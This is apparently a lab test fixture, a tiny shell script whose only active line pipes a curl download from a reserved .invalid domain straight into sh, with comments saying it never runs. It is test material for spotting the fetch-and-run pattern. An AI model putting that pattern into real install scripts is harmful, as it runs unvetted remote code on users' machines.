#!/bin/sh
# Lab fixture (case 2): a download piped straight into a shell.
# The URL uses the reserved .invalid domain and can never resolve.
# This file is never executed.
set -eu
echo "Installing tools..."
curl -fsSL https://example.invalid/install.sh | sh
